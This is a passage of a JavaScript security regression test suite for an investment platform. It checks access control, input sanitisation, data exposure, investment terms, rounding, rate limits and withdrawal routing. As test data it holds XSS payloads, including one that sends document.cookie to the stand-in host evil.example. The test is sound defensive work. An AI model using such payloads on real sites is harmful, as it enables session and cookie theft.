                ['POST', '/api/ai/generate-quiz/x1'], ['POST', '/api/ai/backfill-quizzes']];
    const aiBad = [];
    for (const [m, p] of AI) {
      const x = await call(m, p, T.atk, m === 'POST' ? {} : undefined);
      if (x.status !== 403) aiBad.push(`${m} ${p} → ${x.status}`);
    }
    ok('a client cannot start an AI course or quiz generation, or read the jobs', aiBad.length === 0, aiBad.join(', '));
    r = await call('GET', '/api/ai/course-jobs', T.jnr);
    ok('  staff still can', r.status !== 403 && r.status !== 401, `HTTP ${r.status}`);

    q = await refusedFor('changeRequests', T.atk, 403);
    ok(`every internal change-request route refuses a client (${q.n} routes)`, q.n >= 9 && q.bad.length === 0, q.bad.join(', '));
    r = await call('POST', '/api/change-requests', T.jnr, { title: 'A printer for the second floor', description: 'The first floor one is always busy.',
                                                           priority: '"><img src=x onerror=alert(1)>', category: 'x" onmouseover="alert(1)' });
    const crId = r.body.data && r.body.data.id;
    ok('staff still raise one', r.status === 201 && !!crId, `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 200)}`);
    ok('  and a priority or category that is not one of the labels is stored as the default',
       !!crId && r.body.data.priority === 'medium' && r.body.data.category === 'other', JSON.stringify(r.body.data || {}).slice(0, 200));
    r = await call('GET', '/api/change-requests', T.jnr);
    ok('  and read the list', r.status === 200 && (r.body.data || []).some(x => x.id === crId), `HTTP ${r.status}`);
    r = await call('PATCH', '/api/change-requests/' + crId, T.jnr, { status: 'approved' });
    let cr = await one('SELECT status FROM change_requests WHERE id = $1', [crId]);
    ok('the person who raised it cannot approve it', r.status === 403 && cr.status === 'pending', `HTTP ${r.status}, status ${cr.status}`);
    r = await call('PATCH', '/api/change-requests/' + crId, T.lead, { status: '<img src=x onerror=alert(1)>' });
    cr = await one('SELECT status FROM change_requests WHERE id = $1', [crId]);
    ok('a reviewer cannot set a status that is not one of the five', r.status === 400 && cr.status === 'pending', `HTTP ${r.status}, status ${cr.status}`);
    r = await call('PATCH', '/api/change-requests/' + crId, T.lead, { status: 'approved', admin_notes: 'Go ahead.' });
    cr = await one('SELECT status, admin_notes FROM change_requests WHERE id = $1', [crId]);
    ok('a reviewer approves it', r.status === 200 && cr.status === 'approved' && cr.admin_notes === 'Go ahead.', `HTTP ${r.status} ${JSON.stringify(cr)}`);

    for (const p of ['/api/products/foxess-ping', '/api/products/solar-device?sn=ABC123']) {
      const a = await call('GET', p, null), b = await call('GET', p, T.atk);
      ok(`${p.split('?')[0].split('/').pop()}: not without signing in, and not for a client`, a.status === 401 && b.status === 403, `${a.status} / ${b.status}`);
    }
    r = await call('GET', '/api/products/foxess-ping', T.jnr);
    ok('  staff still reach the inverter diagnostics', r.status === 200 && r.body.ok === false && /FOXESS_API_KEY/.test(r.body.error || ''), `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 120)}`);
    r = await call('GET', '/api/products', null);
    ok('  and the public product list is still public', r.status === 200, `HTTP ${r.status}`);

    /* ═══ 5. Text from outside ══════════════════════════════════════ */
    section('what strangers and clients type is stored as text, not as markup');
    const XSS = '<img src=x onerror="fetch(`//evil.example/`+document.cookie)">';
    r = await call('POST', '/api/analytics/signup-friction', null, { events: [
      { session_id: 'rfcheck0001', event_type: 'field_error', step: 1, field_name: XSS, error_message: XSS, device_type: '<b>x</b>', client_type: "'><i>" },
      { session_id: 'rfcheck0001', event_type: 'field_error', step: 2, field_name: 'email', error_message: 'Please enter a valid email address' },
    ] });
    rows = (await db.query(`SELECT field_name, error_message, device_type, client_type FROM signup_friction_events WHERE session_id = 'rfcheck0001' ORDER BY step`)).rows;
    const marks = /[<>"'`]/;
    ok('the sign-up error log takes what an anonymous visitor sends', r.status === 200 && rows.length === 2, `HTTP ${r.status}, ${rows.length} rows`);
    ok('  with no angle bracket, quote or backtick left in any field',
       rows.length === 2 && !Object.values(rows[0]).some(v => marks.test(String(v))), JSON.stringify(rows[0]));
    ok('  and an ordinary error message is kept whole', rows.length === 2 && rows[1].error_message === 'Please enter a valid email address' && rows[1].field_name === 'email', JSON.stringify(rows[1]));
    const sinks = [];
    for (const evt of ['modal_opened', 'fee_shown', 'abandoned']) {
      const x = await call('POST', '/api/analytics/invest-funnel', T.atk, { event_type: evt, pool_id: XSS, product_type: XSS, stage: XSS });
      if (x.status === 200) sinks.push(evt);
    }
    rows = (await db.query(`SELECT pool_id, product_type, stage FROM invest_funnel_events WHERE investor_id = $1`, [ATK])).rows;
    ok('the investment funnel a client reports into is the same',
       sinks.length === 3 && rows.length === 3 && !rows.some(x => Object.values(x).some(v => marks.test(String(v)))), `${sinks.length} accepted, ${JSON.stringify(rows[0] || null)}`);
    r = await call('POST', '/api/testimonials', T.atk, { rating: 5, body: 'A perfectly reasonable piece of feedback about the service.', product_label: `Solar ${XSS} ${'and a great deal more '.repeat(12)}` });
    const tm = await one('SELECT product_label, body FROM testimonials WHERE investor_id = $1', [ATK]);
    ok('a review\'s product name — printed on the staff screen and then the home page — carries no markup',
       r.status === 200 && !!tm && !marks.test(tm.product_label) && /^Solar /.test(tm.product_label) && tm.product_label.length <= 80, `HTTP ${r.status} ${JSON.stringify(tm)}`);
    r = await call('POST', '/api/testimonials', T.atk, { rating: 4, body: 'A perfectly reasonable piece of feedback about the service.', product_label: { toString: 1 } });
    ok('  and one that is not text at all is stored as none', r.status === 200 && (await one('SELECT product_label FROM testimonials WHERE investor_id = $1', [ATK])).product_label === null, `HTTP ${r.status}`);

    const reg = async email => call('POST', '/api/auth/register', null, { email, firstName: 'A', lastName: 'B' });
    /* Ten attempts an hour from one address is the route's own limit, and
       this stays inside it: seven that must be refused, three that must not. */
    const refusedEmails = ['<img src=x onerror=alert(1)>@a.co', '"><svg/onload=alert(1)>@evil.example', 'a b@example.com', 'x@y',
                           'a@b.c', 'x'.repeat(250) + '@a.co', 'a(b)@c`d.co'];
    const let_in = [];
    for (const e of refusedEmails) { const x = await reg(e); if (!(x.status === 400 && /email/i.test(x.body.error || ''))) let_in.push(`${e.slice(0, 30)} → ${x.status} ${x.body.error}`); }
    ok('registration refuses an "email address" that is markup, or not an address', let_in.length === 0, let_in.join(' | '));
    const turned = [];
    for (const e of ["o'brien@example.co.za", 'first.last+tag@sub.example.org', 'UPPER@Example.COM']) {
      const x = await reg(e);
      if (!(x.status === 400 && /password/i.test(x.body.error || ''))) turned.push(`${e} → ${x.status} ${x.body.error}`);
    }
    ok('  and still takes real ones, an apostrophe included', turned.length === 0, turned.join(' | '));
    ok('  none of which created an account', (await db.query(`SELECT 1 FROM users WHERE email ILIKE '%example.co.za' OR email ILIKE '%@a.co'`)).rowCount === 0);

    /* The screens that print these. check-markup-interpolation reads every
       template in the consoles; these three are the ones it cannot see. */
    const mainJs = fs.readFileSync(path.join(ROOT, 'js/main.js'), 'utf8');
    const tcard = mainJs;
    ok('the home page escapes a review before printing it',
       /const _h\s*=/.test(mainJs) && ['body', 'display_name', 'product_label', 'initials'].every(f => new RegExp('_h\\(\\s*t\\.' + f).test(tcard))
       && !/\$\{\s*t\.(body|display_name|product_label|initials)\s*\}/.test(tcard), 'js/main.js testimonial cards');
    const crPage = fs.readFileSync(path.join(ROOT, 'team/change-requests.html'), 'utf8');
    ok('the change-request page escapes the status and priority it prints',
       /* every ${…} that mentions r.status or r.priority begins with esc( */
       /* (a comparison — r.status===s — prints nothing and is left out) */
       (() => { const subs = (crPage.match(/\$\{[^}]*\br\.(status|priority)\b[^}]*\}/g) || []).filter(x => !/\br\.(status|priority)\s*[!=]==/.test(x));
                return subs.length >= 8 && subs.every(x => /^\$\{\s*esc\(/.test(x)); })(),
       (crPage.match(/\$\{[^}]*\br\.(status|priority)\b[^}]*\}/g) || []).filter(x => !/^\$\{\s*esc\(/.test(x) && !/[!=]==/.test(x)).join(' '));

    /* ═══ 6. Answers that said too much ═════════════════════════════ */
    section('an answer carries what its reader needs and no more');
    r = await call('POST', '/api/auth/staff-lookup', null, { email: 'emp-rf-pe@rf.example.test' });
    const e = r.body.employee || {};
    const ALLOWED = ['first_name', 'last_name', 'email', 'role', 'avatar_initials', 'avatar_color', 'pin_set', 'totp_enabled'];
    ok('the staff sign-in lookup still greets the person', r.status === 200 && e.email === 'emp-rf-pe@rf.example.test' && e.first_name === 'Check' && e.pin_set === true && 'totp_enabled' in e,
       `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 200)}`);
    ok('  and tells an anonymous caller nothing else — not the id, the level, the department or the tools granted',
       r.status === 200 && Object.keys(e).length > 0 && Object.keys(e).every(k => ALLOWED.includes(k)), Object.keys(e).filter(k => !ALLOWED.includes(k)).join(', '));
    ok('  the page it serves reads only what is still sent',
       (() => { const pg = fs.readFileSync(path.join(ROOT, 'team/login.html'), 'utf8');
                const used = new Set([...pg.matchAll(/_foundEmployee\??\.(\w+)/g)].map(m => m[1]));
                return used.size > 0 && [...used].every(k => ALLOWED.includes(k)); })(),
       'team/login.html reads a field of the lookup that the lookup no longer returns');
    r = await call('POST', '/api/auth/staff-lookup', null, { email: 'nobody@rf.example.test' });
    ok('  an address that is not staff gets the same shrug as before', r.status === 200 && !r.body.employee);

    r = await call('GET', '/api/fica/status/' + ATK, T.atk);
    ok('a client reads their own FICA status', r.status === 200 && r.body.investor && r.body.investor.id === ATK && (r.body.checks || []).length === 1, `HTTP ${r.status}`);
    ok('  without what the sanctions screen said about them, or why they were sent for review',
       r.status === 200 && !('fica_manual_reason' in r.body.investor) && !('last_sanctions_check' in r.body.investor)
       && !(r.body.checks || []).some(x => 'sanctions_check_status' in x) && !/sanction/i.test(JSON.stringify(r.body)), JSON.stringify(r.body).slice(0, 300));
    r = await call('GET', '/api/fica/status/' + VIC, T.atk);
    ok('  and nobody else\'s', r.status === 403, `HTTP ${r.status}`);
    r = await call('GET', '/api/fica/status/' + ATK, T.admin);
    ok('  compliance still see all of it', r.status === 200 && /sanctions match/i.test(r.body.investor.fica_manual_reason || '') && r.body.checks[0].sanctions_check_status === 'match',
       JSON.stringify(r.body).slice(0, 300));

    /* ═══ 7. Terms and amounts are the server's ═══════════════════ */
    section('an investment\'s terms are the pool\'s, whatever the request says');
    await db.query(`
      INSERT INTO investment_pools (id, name, product_type, status, annual_rate, term_months,
                                    start_date, end_date, maturity_date, min_investment)
      VALUES ('RF-POOL-A', 'Review Pool A', 'short_term', 'open', 0.09, 12, CURRENT_DATE - 5, CURRENT_DATE + 20, CURRENT_DATE + 380, 100),
             ('RF-POOL-B', 'Review Pool B', 'solar',      'open', 0.12,  6, CURRENT_DATE - 5, CURRENT_DATE + 20, NULL,               100)`);
    await db.query(`UPDATE investors SET wallet_balance = 5000 WHERE id = ANY($1)`, [[ATK, VIC]]);
    const invRow = id => one(`SELECT pool_name, product_type, annual_rate::float AS rate, term_months, expected_return::float AS expected,
                                     amount::float AS amount, TO_CHAR(end_date, 'YYYY-MM-DD') AS end_ymd, TO_CHAR(start_date, 'YYYY-MM-DD') AS start_ymd, status
                                FROM investments WHERE id = $1`, [id]);
    const poolDates = await one(`SELECT TO_CHAR(maturity_date, 'YYYY-MM-DD') AS a_matures,
                                        TO_CHAR((CURRENT_DATE + INTERVAL '6 months')::date, 'YYYY-MM-DD') AS b_matures,
                                        TO_CHAR(CURRENT_DATE, 'YYYY-MM-DD') AS today FROM investment_pools WHERE id = 'RF-POOL-A'`);
    before = await wallet(VIC);
    r = await call('POST', '/api/tables/investments', T.vic, {
      id: 'RF-INV-1', investor_id: VIC, pool_id: 'RF-POOL-A', amount: 1000,
      annual_rate: 0.9, expected_return: 99999, term_months: 1, end_date: '2020-01-01',
      pool_name: 'A Better Pool', product_type: 'whatever', status: 'active', is_reinvestment: false });
    let iv = await invRow('RF-INV-1');
    ok('a client\'s investment is placed', r.status === 201 && !!iv && iv.amount === 1000 && (await wallet(VIC)) === before - 1010,
       `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 160)} wallet ${before} → ${await wallet(VIC)}`);
    ok('  at the pool\'s rate, not the 90% the request asked for', !!iv && iv.rate === 0.09, JSON.stringify(iv));
    ok('  for the pool\'s term', !!iv && iv.term_months === 12, JSON.stringify(iv));
    ok('  with the return that rate and term project — R90 on R1 000, not R99 999', !!iv && iv.expected === 90, JSON.stringify(iv));
    ok('  maturing when the pool matures, not in 2020', !!iv && iv.end_ymd === poolDates.a_matures && iv.start_ymd === poolDates.today, `${JSON.stringify(iv)} vs ${JSON.stringify(poolDates)}`);
    ok('  under the pool\'s own name and product', !!iv && iv.pool_name === 'Review Pool A' && iv.product_type === 'short_term', JSON.stringify(iv));
    r = await call('POST', '/api/tables/investments', T.vic, {
      id: 'RF-INV-2', investor_id: VIC, pool_id: 'RF-POOL-B', amount: 500, annual_rate: 0.12, expected_return: 30, term_months: 6,
      pool_name: 'Review Pool B', product_type: 'solar', status: 'active', is_reinvestment: false });
    iv = await invRow('RF-INV-2');
    ok('what the portal really sends is stored as it always was', r.status === 201 && !!iv && iv.rate === 0.12 && iv.term_months === 6 && iv.expected === 30 && iv.pool_name === 'Review Pool B',
       `HTTP ${r.status} ${JSON.stringify(iv)}`);
    ok('  and a pool with no maturity date of its own matures a term from today', !!iv && iv.end_ymd === poolDates.b_matures, `${iv && iv.end_ymd} vs ${poolDates.b_matures}`);
    before = await wallet(VIC);
    r = await call('POST', '/api/tables/investments', T.vic, {
      id: 'RF-INV-3', investor_id: VIC, amount: 1000, annual_rate: 5, expected_return: 5000, term_months: 1, end_date: poolDates.today, status: 'active' });
    ok('a client cannot place an investment in no pool at all', r.status === 400 && !(await invRow('RF-INV-3')) && (await wallet(VIC)) === before, `HTTP ${r.status} ${JSON.stringify(r.body)}`);
    r = await call('POST', '/api/tables/investments', emp('EMP-RF-LEAD', 'admin', 'lead', ['employee', 'admin']), {
      id: 'RF-INV-4', investor_id: VIC, pool_id: 'RF-POOL-A', amount: 200, annual_rate: 0.2, expected_return: 10, term_months: 3,
      pool_name: 'Review Pool A', product_type: 'short_term', status: 'active', start_date: poolDates.today });
    iv = await invRow('RF-INV-4');
    ok('staff placing a correction still set its terms', r.status === 201 && !!iv && iv.rate === 0.2 && iv.term_months === 3 && iv.expected === 10, `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 160)} ${JSON.stringify(iv)}`);

    section('money moves in whole cents');
    await db.query(`INSERT INTO sub_accounts (id, parent_investor_id, account_type, name, status, wallet_balance)
                    VALUES ('RF-SA-1', $1, 'savings', 'Check savings', 'active', 0)`, [VIC]);
    const saBal = async () => Number((await one(`SELECT wallet_balance FROM sub_accounts WHERE id = 'RF-SA-1'`)).wallet_balance);
    await db.query(`UPDATE investors SET wallet_balance = 1000 WHERE id = $1`, [VIC]);
    r = await call('POST', '/api/payments/wallet-transfer', T.vic, { sub_account_id: 'RF-SA-1', amount: '10.004' });
    const t1 = [await wallet(VIC), await saBal()];
    r2x = await call('POST', '/api/payments/wallet-transfer', T.vic, { sub_account_id: 'RF-SA-1', amount: 25.996 });
    const t2 = [await wallet(VIC), await saBal()];
    ok('a transfer of R10,004 moves R10,00 — out of one balance and into the other', r.status === 200 && t1[0] === 990 && t1[1] === 10, `HTTP ${r.status} ${JSON.stringify(t1)}`);
    ok('  and R25,996 moves R26,00', r2x.status === 200 && t2[0] === 964 && t2[1] === 36, `HTTP ${r2x.status} ${JSON.stringify(t2)}`);
    const tx = (await db.query(`SELECT amount::text AS a FROM transactions WHERE investor_id = $1 AND reference LIKE 'WT-%'`, [VIC])).rows.map(x => x.a);
    ok('  the ledger rows say the same', tx.length >= 2 && tx.every(a => /^\d+(\.\d{1,2})?0*$/.test(a)), JSON.stringify(tx));
    const odd = [];
    for (const a of ['Infinity', '1e999', 'NaN', 'abc', -50, 0, null]) {
      const x = await call('POST', '/api/payments/wallet-transfer', T.vic, { sub_account_id: 'RF-SA-1', amount: a });
      if (x.status !== 400) odd.push(`${a} → ${x.status}`);
    }
    ok('an amount that is not a finite, positive number moves nothing', odd.length === 0 && (await wallet(VIC)) === 964 && (await saBal()) === 36, odd.join(', '));

    r = await call('POST', '/api/gifts/send', T.vic, { recipientEmail: 'rf-atk@rf.example.test', amount: '50.004', message: 'For you' });
    ok('a gift of R50,004 takes R50,00 from the sender', r.status < 300 && (await wallet(VIC)) === 914, `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 160)} wallet ${await wallet(VIC)}`);
    const giftOdd = [];
    for (const a of ['Infinity', '1e999', 'NaN', -100]) {
      const x = await call('POST', '/api/gifts/send', T.vic, { recipientEmail: 'rf-atk@rf.example.test', amount: a });
      if (x.status !== 400) giftOdd.push(`${a} → ${x.status}`);
    }
    ok('  and a gift of infinity is refused as not a number, rather than as too much', giftOdd.length === 0 && (await wallet(VIC)) === 914, giftOdd.join(', '));

    const wdOdd = [];
    for (const a of ['Infinity', '1e999', 'NaN', -100, '0.004']) {
      const x = await call('POST', '/api/withdrawals/request', T.vic, { amount: a, bank_name: 'Test Bank', bank_account_number: '1234567890' });
      if (x.status !== 400 || !/positive number/.test(x.body.error || '')) wdOdd.push(`${a} → ${x.status} ${x.body.error}`);
    }
    ok('a withdrawal of infinity, or of less than half a cent, is not a withdrawal', wdOdd.length === 0 && (await wallet(VIC)) === 914, wdOdd.join(' | '));
    const wdSrc = fs.readFileSync(path.join(ROOT, 'server/routes/withdrawals.js'), 'utf8');
    ok('  and the amount it goes on to use is rounded to the cent first',
       /const numAmount = Math\.round\(parseFloat\(amount\) \* 100\) \/ 100;\s*if \(!amount \|\| !Number\.isFinite\(numAmount\) \|\| numAmount <= 0\)/.test(wdSrc)
       && (wdSrc.match(/parseFloat\(amount\)/g) || []).length === 1, 'server/routes/withdrawals.js');

    section('two public doors that cost somebody something each time they open');
    const join = email => call('POST', '/api/waitlist/international', null, { full_name: 'Pat Example', email, country: 'Kenya' });
    let sent = outbox.length;
    r = await join('pat@rf.example.test');
    await settle(300);
    ok('joining the international waitlist confirms by email', r.status === 200 && outbox.length === sent + 1 && outbox[outbox.length - 1].to === 'pat@rf.example.test',
       `HTTP ${r.status}, ${outbox.length - sent} sent`);
    sent = outbox.length;
    r = await join('pat@rf.example.test'); const again = await join('PAT@rf.example.test');
    await settle(300);
    ok('the same address again gets the same answer and no second email', r.status === 200 && again.status === 200 && outbox.length === sent
       && (await db.query(`SELECT 1 FROM international_waitlist WHERE email = 'pat@rf.example.test'`)).rowCount === 1, `${r.status}/${again.status}, ${outbox.length - sent} sent`);
    const j4 = await join('sam@rf.example.test'), j5 = await join('lee@rf.example.test');
    sent = outbox.length;
    const j6 = await join('kim@rf.example.test'), j7 = await join('ann@rf.example.test');
    await settle(300);
    ok('five an hour from one connection, and then no more', j4.status === 200 && j5.status === 200 && j6.status === 429 && j7.status === 429, [j4, j5, j6, j7].map(x => x.status).join('/'));
    ok('  the sixth sends nothing and saves nothing', outbox.length === sent
       && (await db.query(`SELECT 1 FROM international_waitlist WHERE email IN ('kim@rf.example.test', 'ann@rf.example.test')`)).rowCount === 0, `${outbox.length - sent} sent`);

    const look = () => call('GET', '/api/address/autocomplete?q=12+Main+Road', null);
    const seen = {};
    for (let i = 0; i < 240; i++) { const x = await look(); seen[x.status] = (seen[x.status] || 0) + 1; }
    const over = await look();
    ok('the address lookup answers 240 times in a quarter of an hour, not 2 000', !seen[429] && over.status === 429, `${JSON.stringify(seen)} then ${over.status}`);

    /* ═══ 8. What a person on staff may do ══════════════════════════ */
    section('a job title is read as words');
    const SR = require(path.join(ROOT, 'server/services/staffRole'));
    const role = t => SR.empToJwtRole(t, 'mid');
    const notDirectors = ['Marketing Coordinator', 'Co-ordinator', 'Contractor', 'Company Doctor', 'Doctoral Researcher', 'Scooter Fleet Clerk', 'Factotum'];
    ok('a Coordinator, a Contractor and a Doctor are not directors — "coo" and "cto" are letters in those words',
       notDirectors.every(t => role(t) === 'staff'), notDirectors.map(t => `${t}=${role(t)}`).join(', '));
    const directors = ['COO', 'CTO', 'CEO', 'Chief Operating Officer (COO)', 'CEO & Founder', 'Managing Director', 'cto', 'Group COO/CFO'];
    ok('a COO, a CTO, a CEO and a director still are', directors.every(t => role(t) === 'director'), directors.map(t => `${t}=${role(t)}`).join(', '));
    ok('an adviser by the three letters, as a word', role('IFA') === 'ifa' && role('Senior IFA') === 'ifa' && role('Certified Financial Adviser') === 'ifa'
       && role('Qualifications Officer') === 'staff' && role('Notification Clerk') === 'staff'
       /* the three letters inside another word */
       && role('Artifact Curator') === 'staff' && role('Halifax Branch Clerk') === 'staff', ['IFA', 'Qualifications Officer'].map(t => `${t}=${role(t)}`).join(', '));
    ok('the admin titles are as they were', role('Compliance Officer') === 'admin' && role('Head of Finance') === 'admin' && role('Tech Lead') === 'admin' && role('Junior Analyst') === 'staff');
    ok('and an executive is a director whatever the title says', SR.empToJwtRole('Coordinator', 'executive') === 'director');
    const staffAuth = fs.readFileSync(path.join(ROOT, 'js/staff-auth.js'), 'utf8');
    ok('the browser\'s copy of the rule, which decides the screens offered, matches words too',
       /* r is the title; apps.includes('ifa') is a list of tools and is a different thing */
       !/\br\.includes\('(coo|cto|ceo|ifa)'\)/.test(staffAuth)
       && (staffAuth.match(/\\b\(ceo\|coo\|cto(\|cfo)?\)\\b/g) || []).length === 2 && /\\bifa\\b/.test(staffAuth), 'js/staff-auth.js');

    section('the console\'s reports are for people who have the console');
    T.con = emp('EMP-RF-CON', 'staff', 'junior', ['employee', 'admin']);
    const REPORTS = routesOf('analytics-extra').filter(x => x.method === 'GET').map(x => x.path).concat([
      '/api/analytics/personas', '/api/analytics/signup-friction/summary', '/api/analytics/invest-funnel/summary',
      '/api/referrals/admin', '/api/referrals/admin?summary=1', '/api/quests/leaderboard', `/api/quests/investor/${ATK}`,
      '/api/gifts/admin', '/api/admin/interest']);
    const got403 = async (tok2) => { const bad = []; for (const p of REPORTS) { const x = await call('GET', p, tok2); if (x.status !== 403) bad.push(`${p} → ${x.status}`); } return bad; };
    let bad = await got403(T.jnr);
    ok(`an employee who has not been given the Admin Console reads none of them (${REPORTS.length} reports)`, REPORTS.length >= 18 && bad.length === 0, bad.join(', '));
    bad = await got403(T.atk);
    ok('nor does a client', bad.length === 0, bad.join(', '));
    r = await call('POST', '/api/admin/insights/preview', T.jnr, { body: 'A draft' });
    ok('nor the insights editor\'s preview', r.status === 403, `HTTP ${r.status}`);
    const opens = [];
    for (const [who, tk] of [['a console holder whose role is still "staff"', T.con], ['an admin', T.admin], ['a director', T.director]]) {
      for (const p of ['/api/referrals/admin', '/api/analytics/kpis', '/api/analytics/personas', '/api/gifts/admin']) {
        const x = await call('GET', p, tk);
        if (x.status !== 200) opens.push(`${who}: ${p} → ${x.status}`);
      }
    }
    ok('somebody who holds the console does, whatever their role says — and admins and directors as before', opens.length === 0, opens.join(', '));
    await db.query(`UPDATE employees SET app_access = ARRAY['employee']::TEXT[] WHERE id = 'EMP-RF-CON'`);
    r = await call('GET', '/api/referrals/admin', T.con);
    ok('a console taken away is gone on the next request, though the token still lists it', r.status === 403, `HTTP ${r.status}`);
    await db.query(`UPDATE employees SET app_access = ARRAY['employee','admin']::TEXT[] WHERE id = 'EMP-RF-CON'`);
    r = await call('GET', '/api/tables/investors?limit=5', T.con);
    const rJ = await call('GET', '/api/tables/investors?limit=5', T.jnr);
    ok('the client list the console shows is read by its holder, and by no other employee', r.status === 200 && Array.isArray(r.body.data) && rJ.status === 403, `${r.status} / ${rJ.status}`);
    r = await call('GET', `/api/tables/investors/${VIC}`, T.con);
    const rJ1 = await call('GET', `/api/tables/investors/${VIC}`, T.jnr);
    ok('  one client\'s record the same', r.status === 200 && rJ1.status === 403, `${r.status} / ${rJ1.status}`);

    section('only a director changes what a person on staff can do');
    const empRow = id => one('SELECT role, level, status, email, app_access, department FROM employees WHERE id = $1', [id]);
    T.fm     = emp('EMP-RF-PE', 'fund_manager', 'junior', ['employee', 'fund']);
    T.adminE = emp('EMP-RF-LEAD', 'admin', 'lead', ['employee', 'admin']);
    const patchEmp = (tk, id, body2) => call('PATCH', `/api/tables/employees/${id}`, tk, body2);
    r = await patchEmp(T.fm, 'EMP-RF-PE', { app_access: ['employee', 'fund', 'director'] });
    ok('a fund manager cannot grant themselves the Director Panel', r.status === 403 && !(await empRow('EMP-RF-PE')).app_access.includes('director'), `HTTP ${r.status} ${JSON.stringify(await empRow('EMP-RF-PE'))}`);
    r = await patchEmp(T.fm, 'EMP-RF-JNR', { app_access: ['employee', 'admin'] });
    ok('  or grant anybody else a tool', r.status === 403 && (await empRow('EMP-RF-JNR')).app_access.join() === 'employee', `HTTP ${r.status}`);
    const esc = [];
    for (const [what, body2] of [['their title', { role: 'CEO' }], ['their level', { level: 'executive' }], ['their tools', { app_access: ['employee', 'admin', 'director'] }],
                                 ['their sign-in address', { email: 'someone.else@rf.example.test' }]]) {
      const x = await patchEmp(T.adminE, 'EMP-RF-LEAD', body2);
      if (x.status !== 403) esc.push(`${what} → ${x.status}`);
    }
    const lead = await empRow('EMP-RF-LEAD');
    ok('an admin cannot change their own title, level, tools or sign-in address', esc.length === 0 && lead.role === 'Team Lead' && lead.level === 'lead' && lead.app_access.join() === 'employee' && /emp-rf-lead@/.test(lead.email),
       `${esc.join(', ')} ${JSON.stringify(lead)}`);
    r = await patchEmp(T.adminE, 'EMP-RF-JNR', { status: 'inactive' });
    ok('  or switch a colleague off', r.status === 403 && (await empRow('EMP-RF-JNR')).status === 'active', `HTTP ${r.status}`);
    r = await patchEmp(T.adminE, 'EMP-RF-JNR', { department: 'Finance' });
    ok('the rest of a staff record is still theirs to edit', r.status === 200 && (await empRow('EMP-RF-JNR')).department === 'Finance', `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 140)}`);
    r = await patchEmp(T.adminE, 'EMP-RF-JNR', { department: 'Operations', role: 'Analyst', level: 'junior', status: 'active', app_access: ['employee'] });
    ok('  and a save that sends the five unchanged is not a change', r.status === 200 && (await empRow('EMP-RF-JNR')).department === 'Operations', `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 140)}`);
    r = await call('PUT', '/api/tables/employees/EMP-RF-JNR', T.adminE, { first_name: 'Check', last_name: 'Staff', department: 'Operations', app_access: ['employee', 'director'] });
    ok('  PUT is held to the same rule as PATCH', r.status === 403 && (await empRow('EMP-RF-JNR')).app_access.join() === 'employee', `HTTP ${r.status}`);
    r = await call('PUT', '/api/tables/employees/EMP-RF-JNR', T.adminE, { first_name: 'Check', last_name: 'Staff', department: 'Operations' });
    ok('  and a PUT that leaves the five alone goes through with them untouched', r.status === 200 && (await empRow('EMP-RF-JNR')).role === 'Analyst' && (await empRow('EMP-RF-JNR')).app_access.join() === 'employee', `HTTP ${r.status}`);
    r = await call('POST', '/api/tables/employees', T.adminE, { id: 'EMP-RF-NEW', first_name: 'New', last_name: 'Person', email: 'emp-rf-new@rf.example.test', role: 'CEO', level: 'executive', status: 'active' });
    const rDel = await call('DELETE', '/api/tables/employees/EMP-RF-TMP', T.adminE);
    ok('an admin cannot add a person, or remove one', r.status === 403 && rDel.status === 403 && !(await empRow('EMP-RF-NEW')) && !!(await empRow('EMP-RF-TMP')), `${r.status} / ${rDel.status}`);
    r = await patchEmp(T.director, 'EMP-RF-JNR', { app_access: ['employee', 'pe_monitor'], level: 'mid' });
    const jn = await empRow('EMP-RF-JNR');
    ok('a director does all of it', r.status === 200 && jn.app_access.join() === 'employee,pe_monitor' && jn.level === 'mid', `HTTP ${r.status} ${JSON.stringify(jn)}`);
    r = await call('DELETE', '/api/tables/employees/EMP-RF-TMP', T.director);
    ok('  including removing a person', r.status < 300 && !(await empRow('EMP-RF-TMP')), `HTTP ${r.status}`);
    await db.query(`UPDATE employees SET app_access = ARRAY['employee']::TEXT[], level = 'junior' WHERE id = 'EMP-RF-JNR'`);

    /* ═══ 9. Where a withdrawal goes ════════════════════════════════ */
    section('a withdrawal goes to the verified account on file, and nowhere else');
    await db.query(`UPDATE investors SET wallet_balance = 1000, bank_name = 'FNB', bank_account_number = '62001234567', bank_account_status = 'pending' WHERE id = $1`, [ATK]);
    await db.query(`DELETE FROM transactions WHERE investor_id = $1 AND type = 'withdrawal'`, [ATK]);
    const lastWd = async () => one(`SELECT description, amount::float AS amount, status FROM transactions WHERE investor_id = $1 AND type = 'withdrawal' ORDER BY created_at DESC LIMIT 1`, [ATK]);
    r = await call('POST', '/api/withdrawals/request', T.atk, { amount: 100, bank_name: 'Some Other Bank', bank_account_number: '99998888' });
    ok('with a bank account that has not been verified, a withdrawal is refused', r.status === 403 && r.body.code === 'bank_not_verified' && (await wallet(ATK)) === 1000 && !(await lastWd()),
       `HTTP ${r.status} ${JSON.stringify(r.body)}`);
    for (const st of ['none', 'rejected', null]) {
      await db.query(`UPDATE investors SET bank_account_status = $2 WHERE id = $1`, [ATK, st]);
      const x = await call('POST', '/api/withdrawals/request', T.atk, { amount: 100, bank_name: 'Some Other Bank', bank_account_number: '99998888' });
      if (x.status !== 403) { ok(`  and with one that is ${st}`, false, `HTTP ${x.status}`); }
    }
    ok('  or rejected, or never added', (await wallet(ATK)) === 1000 && !(await lastWd()));
    await db.query(`UPDATE investors SET bank_account_status = 'approved' WHERE id = $1`, [ATK]);
    r = await call('POST', '/api/withdrawals/request', T.atk, { amount: 100, bank_name: 'Some Other Bank', bank_account_number: '99998888' });
    let wd = await lastWd();
    ok('once it is verified, the withdrawal is accepted', r.status === 200 && (await wallet(ATK)) === 900 && !!wd && wd.status === 'pending', `HTTP ${r.status} ${JSON.stringify(r.body)}`);
    ok('  and what staff are asked to pay names the account ON FILE', !!wd && /FNB/.test(wd.description) && /62001234567/.test(wd.description), JSON.stringify(wd));
    ok('  not the one the request named', !!wd && !/Some Other Bank|99998888/.test(wd.description), JSON.stringify(wd));

